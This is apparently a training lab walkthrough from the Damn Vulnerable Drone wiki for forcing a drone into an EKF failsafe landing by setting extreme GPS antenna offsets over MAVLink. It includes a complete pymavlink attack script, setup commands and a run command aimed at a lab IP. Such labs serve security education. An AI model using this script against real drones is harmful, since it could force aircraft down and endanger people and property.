# GPS Offset Glitching

**Category:** Denial of Service

**Tagline:** *Inducing a GPS glitch by skewing GPS position offsets to force the drone into an EKF failsafe, triggering a forced landing.*

**Source:** [Damn Vulnerable Drone Wiki](https://github.com/nicholasaleks/Damn-Vulnerable-Drone/wiki/GPS-Offset-Glitching)

---

## Description

The GPS Offset Attack involves manipulating the GPS position offset parameters to induce a GPS glitch. By setting the GPS offsets to their maximum values, the drone's position data becomes highly inaccurate, causing the EKF (Extended Kalman Filter) to detect inconsistencies and triggering a failsafe that forces the drone to land.

---

## Resources

- [ArduPilot Documentation](https://ardupilot.org/copter/docs/parameters.html)
- [MAVLink Protocol](https://mavlink.io/en/)
- [ArduCopter Parameters - GPS_POS1_X](https://ardupilot.org/copter/docs/parameters.html#gps-pos1-x-antenna-x-position-offset)

---

## Solution Guide

### Step 1. Setup

```bash
sudo apt-get update
sudo apt-get install python3 python3-pip
pip3 install pymavlink
```

### Step 2. Create the Script

Save the following code as `gps_offset_attack.py`:

```python
from pymavlink import mavutil
import sys

def connect_drone(target_ip, target_port):
    master = mavutil.mavlink_connection(f'tcp:{target_ip}:{target_port}')
    master.wait_heartbeat()
    print(f"Connected: System {master.target_system}")
    return master

def set_gps_offset(master, x_offset, y_offset, z_offset):
    """Set GPS antenna position offsets to cause EKF glitch"""
    params = {
        'GPS_POS1_X': x_offset,
        'GPS_POS1_Y': y_offset,
        'GPS_POS1_Z': z_offset,
    }
    for param, value in params.items():
        master.mav.param_set_send(
            master.target_system,
            master.target_component,
            param.encode('utf-8'),
            value,
            mavutil.mavlink.MAV_PARAM_TYPE_REAL32
        )
        print(f"Set {param} = {value}")

if __name__ == '__main__':
    target_ip = sys.argv[1] if len(sys.argv) > 1 else '10.13.0.3'
    master = connect_drone(target_ip, 5760)

    # Set extreme offsets to cause EKF failsafe
    set_gps_offset(master, 100.0, 100.0, 100.0)
    print("GPS offset attack executed. EKF failsafe should trigger.")
```

### Step 3. Run the Script

```bash
python3 gps_offset_attack.py 10.13.0.3
```

### Expected Behavior

1. Drone receives the manipulated GPS offset parameters
2. EKF detects position inconsistency between GPS and IMU
3. EKF variance exceeds threshold → failsafe triggers
4. Drone enters LAND mode automatically

### Key Parameters

| Parameter | Description |
|-----------|-------------|
| `GPS_POS1_X` | GPS antenna X offset from CG (meters) |
| `GPS_POS1_Y` | GPS antenna Y offset from CG (meters) |
| `GPS_POS1_Z` | GPS antenna Z offset from CG (meters) |
| `EK3_CHECK_SCALE` | EKF innovation gate — lower = more sensitive |
